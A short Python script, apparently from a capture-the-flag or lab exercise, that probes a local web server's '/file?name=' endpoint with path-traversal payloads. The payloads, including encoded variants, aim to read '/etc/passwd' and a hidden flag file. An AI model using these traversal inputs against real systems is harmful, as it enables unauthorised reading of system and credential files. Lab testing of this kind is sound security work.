#!/usr/bin/env python3
"""只测路径穿越/任意文件读（找对路径）。"""
import sys
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:8766"


def get(p):
    try:
        r = urllib.request.urlopen(BASE + p, timeout=10)
        return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)[:60]


tests = [
    "public.txt",
    "_secret/flag.txt",
    "./_secret/flag.txt",
    "../target_files/_secret/flag.txt",
    "..%2f_secret%2fflag.txt",
    "../../etc/passwd",
    "/etc/passwd",
    "....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
]
for t in tests:
    q = urllib.parse.quote(t, safe="")
    c, b = get("/file?name=" + q)
    hit = "FLAG" in b or "root:" in b
    print("%-40s rc=%3s hit=%s %r" % (t, c, hit, b.strip()[:40]))
